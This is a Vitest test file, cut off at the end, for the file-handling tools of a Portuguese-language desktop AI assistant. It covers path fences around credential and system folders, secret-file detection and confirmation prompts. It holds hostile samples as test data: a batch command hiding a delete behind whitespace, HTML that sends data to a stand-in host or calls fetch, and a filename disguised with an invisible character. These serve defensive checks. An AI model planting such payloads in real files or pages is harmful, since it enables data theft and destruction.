import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, sep } from 'node:path';
import { afterAll, beforeEach, describe, expect, it } from 'vitest';
import { Assistente } from '../nucleo/assistente';
import { juntarConfig } from '../nucleo/config';
import { Deposito } from '../nucleo/deposito';
import { validar } from '../nucleo/esquema';
import { Registro, type Resultado } from '../nucleo/ferramentas/registro';
import { interpretar } from '../nucleo/intencoes';
import type { DoServidor } from '../nucleo/protocolo';
import { PASTAS_DO_APP } from '../servidor/caminhos';
import { ferramentasDeArquivos, paginaFalaSozinha } from '../servidor/ferramentas/arquivos';
import { ferramentasDeMexer } from '../servidor/ferramentas/mexer';
import { temCaminhoComprido } from '../servidor/lixeira';
import { Lugares } from '../servidor/lugares';
import { guardaSegredo, segredoDentro } from '../servidor/segredo';

// O caminho temporário pode vir com nome curto (RUNNER~1), e a resposta sai sempre com o real.
const base = realpathSync.native(mkdtempSync(join(tmpdir(), 'menoli-mexer-')));
afterAll(() => rmSync(base, { recursive: true, force: true }));
let n = 0;
let casa: string;
let docs: string;
let lixo: string[];
let deposito: Deposito;
let registro: Registro;
let lugares: Lugares;

beforeEach(() => {
  casa = join(base, String(++n));
  docs = join(casa, 'Documents');
  for (const p of ['Documents', 'Downloads', 'Desktop', '.ssh', 'fechada', 'lixeira']) mkdirSync(join(casa, p), { recursive: true });
  lixo = [];
  lugares = new Lugares(casa, [join(casa, 'fechada')], false);
  registro = new Registro(ferramentasDeMexer(lugares, async (l) => { for (const c of l) { lixo.push(c); renameSync(c, join(casa, 'lixeira', String(lixo.length))); } }, join(casa, 'versoes')));
  deposito = new Deposito();
  deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pc' }); });
});

const fazer = async (nome: string, args: Record<string, unknown>): Promise<Resultado> => {
  const f = registro.obter(nome)!;
  const v = validar(f.parametros, args);
  if (!v.ok) throw new Error(v.erro);
  return f.executar(v.args, { deposito, agora: () => new Date(), sinal: new AbortController().signal, origem: 'ia', pedido: '', conversa: [] } as never);
};
const por = (c: string, t = 'x') => { writeFileSync(join(casa, c), t); return join(casa, c); };
const ler = (c: string) => readFileSync(join(casa, c), 'utf8');

describe('criar e editar', () => {
  it('sem pasta vai para Documentos e nunca substitui', async () => {
    await fazer('criar_arquivo', { caminho: 'nota.txt', conteudo: 'um' });
    const r = await fazer('criar_arquivo', { caminho: 'nota.txt', conteudo: 'dois' });
    expect([ler('Documents/nota.txt'), ler('Documents/nota (2).txt')]).toEqual(['um', 'dois']);
    await r.desfazer!();
    expect(lixo).toEqual([join(docs, 'nota (2).txt')]);
  });
  it('não desfaz a criação de um arquivo que a pessoa já mudou', async () => {
    const r = await fazer('criar_arquivo', { caminho: 'nota.txt', conteudo: 'um' });
    por('Documents/nota.txt', 'meu texto');
    await expect(r.desfazer!()).rejects.toThrow('mudou');
    expect(lixo).toEqual([]);
  });
  it('Word e Excel: cria, muda, desfaz e guarda a versão de antes', async () => {
    const r = await fazer('criar_arquivo', { caminho: 'gastos.xls', conteudo: '| Item | Valor |\n|--|--|\n| Luz | R$ 10,00 |\n| Total | =SOMA(B2:B2) |' });
    const c = r.rastro![0]!.caminho;
    expect(c).toMatch(/gastos\.xlsx$/);
    const antes = readFileSync(c);
    const e = await fazer('editar_arquivo', { caminho: c, modo: 'acrescentar', novo: 'Água;R$ 5,50' });
    expect(e.texto).toContain('Entrou na linha 3');
    const f = registro.obter('editar_arquivo')!;
    expect(await f.detalhe!({ caminho: c, modo: 'trocar_todos', trecho: 'Luz', novo: 'Gás' }, deposito.ler().config)).toContain('Gás');
    expect(readFileSync(join(casa, 'versoes', readdirSync(join(casa, 'versoes'))[0]!)).equals(antes)).toBe(true);
    expect(await e.desfazer!()).toContain('Voltei');
    expect(readFileSync(c).equals(antes)).toBe(true);
    await expect(fazer('editar_arquivo', { caminho: c, modo: 'trocar', trecho: 'Nada', novo: 'x' })).rejects.toThrow('Não achei isso');
    await fazer('editar_arquivo', { caminho: c, modo: 'tudo', novo: 'a;b\n1;2' });
    await expect(r.desfazer!()).rejects.toThrow('mudou');
    const w = await fazer('criar_arquivo', { caminho: 'carta.docx', conteudo: '# Oi' });
    expect(await w.desfazer!()).toContain('Lixeira');
    await expect(fazer('criar_arquivo', { caminho: 'a.pdf', conteudo: 'x' })).rejects.toThrow('pelo aplicativo');
    writeFileSync(join(docs, 'velho.doc'), 'x');
    await expect(fazer('editar_arquivo', { caminho: 'velho.doc', modo: 'acrescentar', novo: 'x' })).rejects.toThrow('formato antigo');
  });
  it('não finge criar imagem e avisa sobre arquivo que roda', async () => {
    await expect(fazer('criar_arquivo', { caminho: 'a.png', conteudo: 'x' })).rejects.toThrow('ainda não crio');
    const f = registro.obter('criar_arquivo')!;
    const c = deposito.ler().config;
    for (const caminho of ['a.ps1', 'a.PS1 ', 'a.ahk', 'a.wsc', 'a.dotm']) expect(await f.exige!({ caminho }, c), caminho).toMatch(/roda/);
    for (const caminho of ['site/package.json', 'CLAUDE.md', '.claude/x.json', 'site/.vscode/tasks.json', '.bashrc']) expect(await f.exige!({ caminho }, c), caminho).toMatch(/Outros programas/);
    for (const caminho of ['a.txt', '../a.txt', 'versao 1.2/a.md']) expect(await f.exige!({ caminho }, c), caminho).toBeNull();
    expect(await registro.obter('mover_arquivo')!.exige!({ origem: 'a.txt', destino: 'a.bat' }, c)).toMatch(/roda/);
    expect(await f.detalhe!({ caminho: 'CLAUDE.md', conteudo: `${'x '.repeat(600)}FIM` }, c)).toMatch(/FIM$/);
    expect(await f.detalhe!({ caminho: 'a.bat', conteudo: `${'rem '.repeat(400)}FIM` }, c)).toMatch(/FIM$/);
    await expect(fazer('criar_arquivo', { caminho: '.env', conteudo: 'x' })).rejects.toThrow('senha');
  });
  it('troca só um trecho único, guarda a versão anterior e volta', async () => {
    por('Documents/a.txt', 'casa azul\r\ncasa verde\r\n');
    await expect(fazer('editar_arquivo', { caminho: 'a.txt', modo: 'trocar', trecho: 'casa', novo: 'x' })).rejects.toThrow('2 vezes');
    const r = await fazer('editar_arquivo', { caminho: 'a.txt', modo: 'trocar', trecho: 'azul\ncasa', novo: '$& preta\ncasa' });
    expect(ler('Documents/a.txt')).toBe('casa $& preta\r\ncasa verde\r\n');
    expect(readFileSync(join(casa, 'versoes', readdirSync(join(casa, 'versoes'))[0]!), 'utf8')).toBe('casa azul\r\ncasa verde\r\n');
    await r.desfazer!();
    expect(ler('Documents/a.txt')).toBe('casa azul\r\ncasa verde\r\n');
  });
  it('conta o antes e o depois, e o cartão mostra a diferença', async () => {
    por('Documents/a.txt', 'um\r\ndois\r\n');
    const f = registro.obter('editar_arquivo')!, c = deposito.ler().config;
    const args = { caminho: 'a.txt', modo: 'trocar', trecho: 'dois', novo: 'três' };
    expect(await f.diferenca!(args, c)).toMatchObject({ caminho: join(docs, 'a.txt'), mais: 1, menos: 1 });
    expect(ler('Documents/a.txt')).toBe('um\r\ndois\r\n');
    expect((await fazer('editar_arquivo', args)).mudou!.ler()).toEqual({ antes: 'um\r\ndois\r\n', depois: 'um\r\ntrês\r\n' });
    expect((await fazer('criar_arquivo', { caminho: 'b.txt', conteudo: 'oi' })).mudou).toMatchObject({ caminho: join(docs, 'b.txt') });
    // No que roda ao abrir, as linhas só valem quando mostram tudo. Documento do Office não é linha de texto, e senha não aparece.
    por('Documents/x.bat', 'echo 1'); por('Documents/senhas.txt', 'a');
    expect(await f.diferenca!({ caminho: 'x.bat', modo: 'tudo', novo: 'b' }, c)).toMatchObject({ mais: 1 });
    for (const novo of [`echo oi ${' '.repeat(700)}& del x`, 'echo\n'.repeat(400)]) expect(await f.diferenca!({ caminho: 'x.bat', modo: 'tudo', novo }, c)).toBeNull();
    expect(await f.diferenca!({ caminho: 'senhas.txt', modo: 'tudo', novo: 'b' }, c)).toBeNull();
    const d = await fazer('criar_arquivo', { caminho: 'c.docx', conteudo: 'oi' });
    expect(d.mudou).toBeUndefined();
    expect(await f.diferenca!({ caminho: 'c.docx', modo: 'acrescentar', novo: 'b' }, c)).toBeNull();
  });
  it('troca todas as vezes, e o cartão diz quantas', async () => {
    por('Documents/a.txt', 'casa azul\r\ncasa verde\r\n');
    const args = { caminho: 'a.txt', modo: 'trocar_todos', trecho: 'casa', novo: '$& nova' };
    expect(await registro.obter('editar_arquivo')!.detalhe!(args, deposito.ler().config)).toContain('Sai (2 vezes):\ncasa');
    const r = await fazer('editar_arquivo', args);
    expect(ler('Documents/a.txt')).toBe('$& nova azul\r\n$& nova verde\r\n');
    await r.desfazer!();
    expect(ler('Documents/a.txt')).toBe('casa azul\r\ncasa verde\r\n');
    await expect(fazer('editar_arquivo', { ...args, trecho: 'prédio' })).rejects.toThrow('Não achei esse trecho');
    await expect(fazer('editar_arquivo', { ...args, trecho: '' })).rejects.toThrow('Não achei esse trecho');
  });
  it('não edita arquivo que não é texto nem o que parece guardar senha', async () => {
    writeFileSync(join(docs, 'foto.txt'), Buffer.from([0xff, 0xd8, 0, 1]));
    await expect(fazer('editar_arquivo', { caminho: 'foto.txt', modo: 'acrescentar', novo: 'x' })).rejects.toThrow('UTF-8');
    por('Documents/senhas.txt');
    await expect(fazer('editar_arquivo', { caminho: 'senhas.txt', modo: 'tudo', novo: '' })).rejects.toThrow('senha');
  });
});

describe('mover, copiar, renomear e apagar', () => {
  it('move vários de uma vez, sem substituir, e desfaz', async () => {
    por('Downloads/a.txt', 'novo'); por('Downloads/b.txt'); mkdirSync(join(docs, 'Notas')); por('Documents/Notas/a.txt', 'antigo');
    const r = await fazer('mover_arquivo', { origem: 'Downloads/a.txt\nDownloads/b.txt', destino: 'Documentos/Notas' });
    expect(readdirSync(join(docs, 'Notas')).sort()).toEqual(['a (2).txt', 'a.txt', 'b.txt']);
    expect(ler('Documents/Notas/a.txt')).toBe('antigo');
    await r.desfazer!();
    expect(readdirSync(join(casa, 'Downloads')).sort()).toEqual(['a.txt', 'b.txt']);
    expect(ler('Downloads/a.txt')).toBe('novo');
  });
  it('organiza com um plano só e um desfazer volta tudo, até as pastas novas', async () => {
    por('Downloads/a.jpg'); por('Downloads/b.txt'); mkdirSync(join(casa, 'Downloads', 'Textos'));
    const args = { pasta: 'Downloads', plano: 'a.jpg => Fotos/2027\nb.txt -> Textos' };
    expect(await registro.obter('organizar_arquivos')!.detalhe!(args, deposito.ler().config)).toMatch(/2 itens[^]*2027\n  a\.jpg[^]*Textos\n  b\.txt/);
    const r = await fazer('organizar_arquivos', args);
    expect(existsSync(join(casa, 'Downloads', 'Fotos', '2027', 'a.jpg'))).toBe(true);
    await r.desfazer!();
    expect(readdirSync(join(casa, 'Downloads')).sort()).toEqual(['Textos', 'a.jpg', 'b.txt']);
  });
  it('plano com linha errada, repetida ou para lugar fechado não move nada', async () => {
    por('Downloads/a.jpg');
    for (const plano of ['a.jpg', 'a.jpg => X\na.jpg => Y', `a.jpg => ${join(casa, 'fechada')}`]) {
      await expect(fazer('organizar_arquivos', { pasta: 'Downloads', plano }), plano).rejects.toThrow();
    }
    expect(readdirSync(join(casa, 'Downloads'))).toEqual(['a.jpg']);
  });
  it('copia pasta inteira e não deixa colocar dentro dela mesma', async () => {
    mkdirSync(join(docs, 'P', 'Q'), { recursive: true }); por('Documents/P/Q/x.txt', 'oi');
    await fazer('copiar_arquivo', { origem: 'P', destino: 'Desktop' });
    por('Downloads/contrato.txt', 'c'); por('Downloads/LICENSE', 'l');
    const copia = await fazer('copiar_arquivo', { origem: 'Downloads/contrato.txt', destino: 'Downloads/backup' });
    expect(ler('Downloads/backup/contrato.txt')).toBe('c');
    await copia.desfazer!();
    expect(existsSync(join(casa, 'Downloads/backup/contrato.txt'))).toBe(false);
    await fazer('copiar_arquivo', { origem: 'Downloads/LICENSE', destino: 'Downloads/COPIA' });
    expect(ler('Downloads/COPIA')).toBe('l');
    await fazer('copiar_arquivo', { origem: 'P', destino: 'P2' });
    expect(existsSync(join(casa, 'P2', 'P'))).toBe(false);
    expect(ler('Desktop/P/Q/x.txt')).toBe('oi');
    await expect(fazer('mover_arquivo', { origem: 'P', destino: 'P/Q' })).rejects.toThrow('dentro dela mesma');
  });
  it('renomeia mantendo a extensão e recusa nome ocupado ou com barra', async () => {
    por('Documents/a.txt'); por('Documents/c.txt');
    await fazer('renomear_arquivo', { caminho: 'a.txt', nome: 'b' });
    expect(existsSync(join(docs, 'b.txt'))).toBe(true);
    await expect(fazer('renomear_arquivo', { caminho: 'b.txt', nome: 'c.txt' })).rejects.toThrow('Já existe');
    await expect(fazer('renomear_arquivo', { caminho: 'b.txt', nome: '../fora' })).rejects.toThrow('barras');
  });
  it('apagar manda para a Lixeira, e não toca nas pastas principais', async () => {
    const a = por('Documents/a.txt');
    await fazer('apagar_arquivo', { origem: 'a.txt' });
    expect(lixo).toEqual([a]);
    for (const origem of ['Documentos', '~', join(casa, 'fechada'), join(casa, '..')]) await expect(fazer('apagar_arquivo', { origem })).rejects.toThrow();
    expect(lixo).toHaveLength(1);
  });
  it('atalho não vale pela pasta para onde ele aponta', async () => {
    mkdirSync(join(casa, 'Projetos')); por('Projetos/a.txt');
    symlinkSync(join(casa, 'Projetos'), join(docs, 'atalho'), 'junction');
    for (const [f, a] of [['apagar_arquivo', { origem: 'atalho' }], ['mover_arquivo', { origem: 'atalho', destino: 'Desktop' }], ['renomear_arquivo', { caminho: 'atalho', nome: 'x' }]] as const) await expect(fazer(f, a), f).rejects.toThrow('atalho para outro lugar');
    expect([lixo, readdirSync(join(casa, 'Projetos'))]).toEqual([[], ['a.txt']]);
    await fazer('apagar_arquivo', { origem: 'atalho/a.txt' });
    expect(lixo).toEqual([join(casa, 'Projetos', 'a.txt')]);
  });
  it('a pasta liberada não sai do lugar, só o que está dentro', async () => {
    const livre = join(casa, 'Livre'); mkdirSync(join(livre, 'dentro'), { recursive: true });
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pastas', pastasBusca: [livre] }); });
    await expect(fazer('apagar_arquivo', { origem: livre })).rejects.toThrow('liberou');
    await fazer('apagar_arquivo', { origem: join(livre, 'dentro') });
    expect(lixo).toEqual([join(livre, 'dentro')]);
  });
  it('pasta com arquivo de senha pergunta mesmo liberada, dizendo qual é', async () => {
    mkdirSync(join(docs, 'site', 'api'), { recursive: true }); por('Documents/site/api/.env'); mkdirSync(join(docs, 'limpa'));
    const c = deposito.ler().config;
    const exige = (nome: string, a: Record<string, string>) => registro.obter(nome)!.exige!(a, c);
    for (const [f, a] of [['mover_arquivo', { origem: 'site', destino: 'Desktop' }], ['copiar_arquivo', { origem: 'site', destino: 'Desktop' }], ['apagar_arquivo', { origem: 'site' }], ['renomear_arquivo', { caminho: 'site', nome: 'x' }], ['organizar_arquivos', { pasta: 'Documentos', plano: 'site => Velhos' }]] as const) expect(await exige(f, a), f).toMatch(/\.env/);
    expect(await exige('mover_arquivo', { origem: 'limpa', destino: 'Desktop' })).toBeNull();
    await expect(fazer('mover_arquivo', { origem: 'site/api/.env', destino: 'Desktop' })).rejects.toThrow('senha');
  });
  it('lote com um item proibido não faz nada', async () => {
    por('Downloads/a.txt');
    await expect(fazer('mover_arquivo', { origem: 'Downloads/a.txt\n~/.ssh', destino: 'Documentos' })).rejects.toThrow();
    expect(existsSync(join(casa, 'Downloads', 'a.txt'))).toBe(true);
  });
});

describe('lugares', () => {
  const ver = (c: string) => lugares.conferir(c, { acessoArquivos: 'pc', pastasBusca: [] });
  it('no PC inteiro, senhas, sistema e rede continuam fechados, mesmo por atalho', async () => {
    symlinkSync(join(casa, '.ssh'), join(docs, 'atalho'), 'junction');
    for (const c of ['~/.ssh/id_rsa', 'atalho/x', '~/fechada/x', '\\\\servidor\\pasta', '//servidor/pasta']) await expect(ver(c), c).rejects.toThrow();
    expect((await ver('Área de Trabalho/x.txt')).caminho).toBe(join(casa, 'Desktop', 'x.txt'));
  });
  it('as cercas valem mesmo quando a casa e a lista chegam por um atalho', async () => {
    const outra = `${casa}-atalho`;
    symlinkSync(casa, outra, 'junction');
    const l = new Lugares(outra, [join(outra, 'fechada'), join(outra, 'AindaNaoExiste')], false);
    const pc = { acessoArquivos: 'pc' as const, pastasBusca: [] };
    for (const c of ['~/fechada/x', join(casa, 'fechada', 'x'), join(casa, 'AindaNaoExiste', 'x'), join(casa, '.ssh', 'id_rsa')]) await expect(l.conferir(c, pc), c).rejects.toThrow();
    for (const c of [casa, join(casa, 'Documents')]) expect(() => l.conferirOrigem(c), c).toThrow();
    expect(() => l.conferirOrigem(join(casa, 'Documents', 'a.txt'))).not.toThrow();
  });
  it('as pastas Menoli dele valem sem liberar nada, mas não se viraram um atalho', async () => {
    const nada = { acessoArquivos: 'pastas' as const, pastasBusca: [] };
    mkdirSync(join(casa, 'Pictures', 'Menoli'), { recursive: true });
    const print = join(casa, 'Pictures', 'Menoli', 'Print.png');
    expect((await lugares.conferir(print, nada)).caminho).toBe(print);
    for (const c of [join(casa, 'Pictures', 'praia.png'), join(casa, 'Pictures', 'Menoli', '..', 'praia.png'), join(casa, 'Pictures', 'Menoli de outro', 'x.png'), join(docs, 'a.txt')]) await expect(lugares.conferir(c, nada), c).rejects.toThrow('liberada');
    rmSync(join(casa, 'Pictures', 'Menoli'), { recursive: true });
    symlinkSync(docs, join(casa, 'Pictures', 'Menoli'), 'junction');
    await expect(lugares.conferir(join(casa, 'Pictures', 'Menoli', 'a.txt'), nada)).rejects.toThrow('liberada');
  });
  it('nome com letra invisível e perfil do PowerShell ficam fechados', async () => {
    await expect(ver('foto\u202egpj.exe')).rejects.toThrow('invisíveis');
    await expect(ver('Documentos/WindowsPowerShell/profile.ps1')).rejects.toThrow('sistema');
    for (const p of PASTAS_DO_APP) await expect(new Lugares(casa, undefined, false).conferir(join(p, 'package.json'), { acessoArquivos: 'pc', pastasBusca: [] }), p).rejects.toThrow('sistema');
  });
  it('sabe o que guarda senha e o que só fala disso', async () => {
    for (const c of ['.env', '.env.local', 'prod.env', 'id_rsa', 'chave.pem', 'putty.ppk', '.npmrc', 'Senhas.xlsx', 'minhasenha.txt', 'passwords.csv', 'credenciais banco.docx', 'client_secret_12.json', 'clientSecret.json', 'token.txt', 'token', 'api-key.txt']) expect(guardaSegredo(c), c).toBe(true);
    for (const c of ['+9 BILHÕES de Tokens GRÁTIS.mp4', 'Como criar uma senha forte.mp4', 'secretaria.docx', 'resenha.txt', 'desenhar.txt', 'desenha isso.png', 'reset-password.tsx', 'tokens.md', 'Tokens infinitos.docx', 'Tokenização.txt', 'secretario.txt', 'nota.txt']) expect(guardaSegredo(c), c).toBe(false);
    expect(await segredoDentro(docs)).toBeNull();
    por('Documents/a.txt'); por('Documents/b.txt');
    expect(await segredoDentro(docs, 1)).toBeUndefined();
  });
  it('caminho comprido demais não vai para a Lixeira do Windows', async () => {
    const f = join(docs, 'p', 'x'.repeat(60)); mkdirSync(f, { recursive: true });
    expect(await temCaminhoComprido(join(docs, 'p'), docs.length + 40)).toBe(true);
    expect(await temCaminhoComprido(join(docs, 'p'), docs.length + 80)).toBe(false);
  });
  it('acha pasta pelo nome e abre, mas não abre pasta que roda', async () => {
    mkdirSync(join(docs, 'Trabalho', 'Projeto Menoli'), { recursive: true }); mkdirSync(join(docs, 'Calc.app')); por('Documents/projeto menoli.txt');
    const abertos: string[] = [];
    const [busca, abrir] = ferramentasDeArquivos(async (c) => { abertos.push(c); }, lugares).filter((f) => f.nome !== 'ler_arquivo');
    const ctx = { deposito, sinal: new AbortController().signal } as never;
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pastas', pastasBusca: [docs] }); });
    expect((await busca!.executar({ termo: 'projeto menoli' }, ctx)).texto).toContain(`${join(docs, 'Trabalho', 'Projeto Menoli')}${sep}`);
    await abrir!.executar({ caminho: 'projeto menoli' }, ctx);
    expect(abertos).toEqual([join(docs, 'Trabalho', 'Projeto Menoli')]);
    // O nome da pasta não tem a palavra "projeto", mas quem fala diz.
    mkdirSync(join(docs, 'Trabalho', 'foguete azul'), { recursive: true });
    await abrir!.executar({ caminho: 'projeto foguete azul' }, ctx);
    expect(abertos.at(-1)).toBe(join(docs, 'Trabalho', 'foguete azul'));
    await expect(Promise.resolve(abrir!.executar({ caminho: 'Calc.app' }, ctx))).rejects.toThrow('Permitir tudo');
    await expect(Promise.resolve(abrir!.executar({ caminho: 'inexistente' }, ctx))).rejects.toThrow('Não achei');
  });
  it('lista uma pasta pelo nome, só no que está liberado', async () => {
    mkdirSync(join(docs, 'Viagem 2026')); mkdirSync(join(casa, 'Downloads', 'Fotos antigas')); mkdirSync(join(casa, 'Desktop', 'fotos-antigas')); mkdirSync(join(casa, 'Desktop', 'Contas')); por('Documents/Viagem 2026/roteiro.txt');
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pastas', pastasBusca: [join(casa, 'Downloads'), docs] }); });
    expect((await fazer('listar_pasta', { caminho: 'viagem 2026' })).texto).toContain('roteiro.txt');
    await expect(fazer('listar_pasta', { caminho: 'contas' })).rejects.toThrow('Não achei');
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pastas', pastasBusca: [join(casa, 'Downloads'), docs, join(casa, 'Desktop')] }); });
    await expect(fazer('listar_pasta', { caminho: 'fotos_antigas' })).rejects.toThrow('mais de uma');
  });
  it('lista a pasta e acha os maiores', async () => {
    por('Downloads/grande.bin', 'x'.repeat(5000)); por('Downloads/p.txt');
    expect((await fazer('listar_pasta', { caminho: 'Downloads', ordem: 'tamanho' })).texto).toMatch(/0 pastas e 2 arquivos.\ngrande\.bin/);
    expect((await fazer('arquivos_grandes', { caminho: '~' })).texto).toMatch(/^Os maiores:\n.+grande\.bin/);
  });
});

describe('confirmação', () => {
  const montar = () => {
    const saidas: DoServidor[] = [];
    const passos = [{ texto: '', chamadas: [{ id: 'c', nome: 'apagar_arquivo', args: { origem: 'a.txt' } }] }, { texto: 'pronto', chamadas: [] }];
    const a = new Assistente({ deposito, registro, agora: () => new Date(), nomeProvedor: (i) => i, prazoConfirmacaoMs: 40, emitir: (m) => saidas.push(m), provedor: async (id) => ({ id, listarModelos: async () => [], passo: async () => passos.shift()! }) });
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { cerebro: 'openai', reserva: [] }); });
    return { a, pedidos: () => saidas.filter((s) => s.tipo === 'confirmacao') as Array<Extract<DoServidor, { tipo: 'confirmacao' }>> };
  };
  it('apagar pergunta mesmo se a pessoa liberou, e mostra o caminho de verdade', async () => {
    const alvo = por('Documents/a.txt');
    deposito.mudar((d) => { d.config.niveis.apagar_arquivo = 'livre'; });
    const { a, pedidos } = montar();
    await a.falar('1', 'joga fora aquele arquivo');
    expect(pedidos()[0]!.pedido.detalhe).toContain(alvo);
    expect(lixo).toEqual([]);
  });
  it('se já dá para ver que não existe, nem pergunta', async () => {
    const { a, pedidos } = montar();
    await a.falar('1', 'joga fora aquele arquivo');
    expect(pedidos()).toEqual([]);
  });
});

it.each([
  ['cria uma pasta chamada Clientes 2027 na área de trabalho', 'criar_pasta', { caminho: 'area de trabalho/Clientes 2027' }],
  ['o que tem na pasta downloads', 'listar_pasta', { caminho: 'downloads' }],
  ['o que tem na pasta viagem 2026', 'listar_pasta', { caminho: 'viagem 2026' }],
  ['abre a pasta de documentos', 'abrir_arquivo', { caminho: 'documentos' }],
  ['abre minha área de trabalho', 'abrir_arquivo', { caminho: 'area de trabalho' }],
  ['abre a pasta do projeto menoli', 'abrir_arquivo', { caminho: 'projeto menoli' }],
  ['cria uma pasta na área de trabalho chamada Clientes', 'criar_pasta', { caminho: 'area de trabalho/Clientes' }],
  ['cria uma pasta nova em documentos com o nome Notas', 'criar_pasta', { caminho: 'documentos/Notas' }],
  ['cria uma pasta Fotos da Viagem', 'criar_pasta', { caminho: 'Fotos da Viagem' }],
  ['abre a pasta de downloads pra mim', 'abrir_arquivo', { caminho: 'downloads' }],
  ['pode abrir minha pasta de vídeos aí, por favor?', 'abrir_arquivo', { caminho: 'vídeos' }],
  ['abre a pasta do projeto menoli pra gente', 'abrir_arquivo', { caminho: 'projeto menoli' }],
  ['entra na pasta de documentos', 'abrir_arquivo', { caminho: 'documentos' }],
  ['cria uma pasta chamada Clientes pra mim, por favor', 'criar_pasta', { caminho: 'Clientes' }],
  ['procura o arquivo contrato pra mim', 'buscar_arquivos', { termo: 'contrato' }],
  ['abre o meu Bloco de Notas pra gente', 'abrir_programa', { nome: 'Bloco de Notas' }],
  ['abre o OBS pra eu gravar', 'abrir_programa', { nome: 'OBS' }],
  ['cria uma pasta de backup', undefined, undefined],
  ['cria uma pasta pra colocar as fotos', undefined, undefined],
])('%s', (frase, acao, args) => {
  const r = interpretar(frase, new Date());
  expect([r?.acao, r?.args]).toEqual([acao, args]);
});

describe('abrir o que ele criou', () => {
  const montar = (criados: string[], autonomo = '') => {
    const abertos: string[] = [];
    const lista = ferramentasDeArquivos(async (c) => { abertos.push(c); }, lugares, undefined, undefined, (b) => criados.filter((c) => c.toLowerCase().includes(b.toLowerCase())));
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { autonomo }); });
    const usar = async (nome: string, args: Record<string, string | number | boolean>, pedido = '') => lista.find((f) => f.nome === nome)!.executar(args, { deposito, sinal: new AbortController().signal, pedido, origem: 'ia' } as never);
    const pergunta = async (nome: string, args: Record<string, string | number>, externo = true) => lista.find((f) => f.nome === nome)!.exigeSempre?.(args, deposito.ler().config, { externo, pedido: '', conversa: 1, vistos: new Set() });
    return { abertos, usar, pergunta };
  };
  it('o último, pelo nome, e o HTML abre', async () => {
    const [padaria, nota] = [por('Desktop/padaria.html', '<h1>Pão</h1>'), por('Documents/nota.txt')];
    const { abertos, usar } = montar([join(casa, 'Desktop', 'sumiu.html'), padaria, nota]);
    expect((await usar('abrir_criado', {})).texto).toBe('Abrindo padaria.html.');
    await usar('abrir_criado', { busca: 'nota' });
    await usar('abrir_arquivo', { caminho: 'padaria.html' });
    await usar('abrir_arquivo', { caminho: 'padaria' });
    expect(abertos).toEqual([padaria, nota, padaria, padaria]);
    await expect(usar('abrir_criado', { busca: 'xadrez' })).rejects.toThrow('Não achei nada que eu tenha criado');
    await expect(montar([]).usar('abrir_criado', {})).rejects.toThrow('Ainda não criei');
  });
  it('quem pede a pasta recebe a pasta, mesmo se a IA mandar abrir a foto', async () => {
    mkdirSync(join(casa, 'Desktop', 'viagem'), { recursive: true });
    const foto = por('Desktop/viagem/praia.png');
    const { abertos, usar } = montar([foto]);
    expect((await usar('abrir_criado', { pasta: true })).texto).toBe('Abrindo a pasta viagem, onde está praia.png.');
    await usar('abrir_criado', { busca: 'praia' }, 'não, eu pedi a pasta');
    await usar('abrir_arquivo', { caminho: 'Desktop/viagem/praia.png' }, 'abre a pasta onde ela está');
    await usar('abrir_arquivo', { caminho: 'Desktop/viagem' }, 'abre a pasta viagem');
    expect(abertos).toEqual(Array(4).fill(dirname(foto)));
    await usar('abrir_criado', {}, 'abre a foto da pasta viagem');
    expect(abertos.at(-1)).toBe(foto);
  });
  it('a pasta dos prints abre mesmo sem nenhum print guardado', async () => {
    mkdirSync(join(casa, 'Pictures', 'Menoli'), { recursive: true });
    const { abertos, usar } = montar([]);
    await usar('abrir_criado', { busca: 'print', pasta: true });
    expect(abertos).toEqual([join(casa, 'Pictures', 'Menoli')]);
  });
  it('acha arquivo pelo nome, e com dois iguais pergunta qual', async () => {
    const um = por('Downloads/contrato.pdf');
    await montar([]).usar('abrir_arquivo', { caminho: 'contrato' });
    por('Documents/contrato.pdf');
    const { abertos, usar } = montar([]);
    await expect(usar('abrir_arquivo', { caminho: 'contrato' })).rejects.toThrow('Achei mais de um');
    await usar('abrir_achado', { numero: 1 });
    expect(abertos).toHaveLength(1);
    expect([um, join(docs, 'contrato.pdf')]).toContain(abertos[0]);
  });
  it('o que roda sozinho só abre com "Permitir tudo", e pergunta depois de ler algo de fora', async () => {
    const bat = por('Desktop/limpar.bat');
    await expect(montar([bat]).usar('abrir_criado', {})).rejects.toThrow('Permitir tudo');
    const { abertos, usar, pergunta } = montar([bat], 'tudo');
    await usar('abrir_criado', {});
    expect(abertos).toEqual([bat]);
    expect(await pergunta('abrir_criado', {}, false)).toBeNull();
    expect(await pergunta('abrir_criado', {})).toContain('pode rodar sozinho');
    expect(await pergunta('abrir_arquivo', { caminho: 'Desktop/limpar.bat' })).toContain('pode rodar sozinho');
  });
  it('página que manda dados embora ao abrir também pergunta', async () => {
    const simples = '<html xmlns="http://www.w3.org/1999/xhtml"><link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet"><a href="https://site.com">site</a><script>document.title = 1 // um\n</script>';
    expect(paginaFalaSozinha(simples)).toBe(false);
    for (const ruim of ['<img src="https://mau.com/?d=segredo">', '<img src=//mau.com/x>', '<script>fetch(u)</script>', '<meta http-equiv="refresh" content="0;url=x">', '<link href="https://fonts.googleapis.com.mau.com/">']) expect(paginaFalaSozinha(ruim), ruim).toBe(true);
    const f = por('Desktop/p.html', '<img src="https://mau.com/?d=segredo">');
    expect(await montar([f], 'tudo').pergunta('abrir_criado', {})).toContain('conversa com a internet');
  });
  it('"Permitir tudo" vale no PC inteiro, menos nos lugares fechados', async () => {
    const fora = por('Downloads/x.txt');
    deposito.mudar((d) => { d.config = juntarConfig(d.config, { acessoArquivos: 'pastas', pastasBusca: [docs] }); });
    await expect(montar([]).usar('abrir_arquivo', { caminho: fora })).rejects.toThrow();
    const { abertos, usar } = montar([], 'tudo');
    await usar('abrir_arquivo', { caminho: fora });
    expect(abertos).toEqual([fora]);
    await expect(usar('abrir_arquivo', { caminho: por('fechada/dados.json') })).rejects.toThrow();
